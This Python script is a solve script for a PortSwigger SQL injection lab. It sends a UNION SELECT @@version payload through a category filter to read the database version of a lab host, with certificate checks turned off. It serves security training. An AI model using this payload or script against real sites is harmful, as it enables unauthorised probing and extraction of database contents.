#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: SQL injection attack, querying the database type and version on MySQL and Microsoft.
Uses a UNION attack to retrieve @@version from the category filter.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings()


def exploit(lab_host: str) -> str:
    url = f"https://{lab_host}/filter"
    payload = "' UNION SELECT @@version,NULL-- -"
    resp = requests.get(url, params={"category": payload}, verify=False)
    match = re.search(r'(\d+\.\d+[\.\d]*[^\s<"]*)', resp.text)
    return match.group(1) if match else f"Version not found. Status: {resp.status_code}"


def main():
    parser = argparse.ArgumentParser(description="SQLi UNION attack to retrieve @@version on MySQL/MSSQL")
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    args = parser.parse_args()
    version = exploit(args.lab_host)
    print(f"[+] Database version: {version}")


if __name__ == "__main__":
    main()
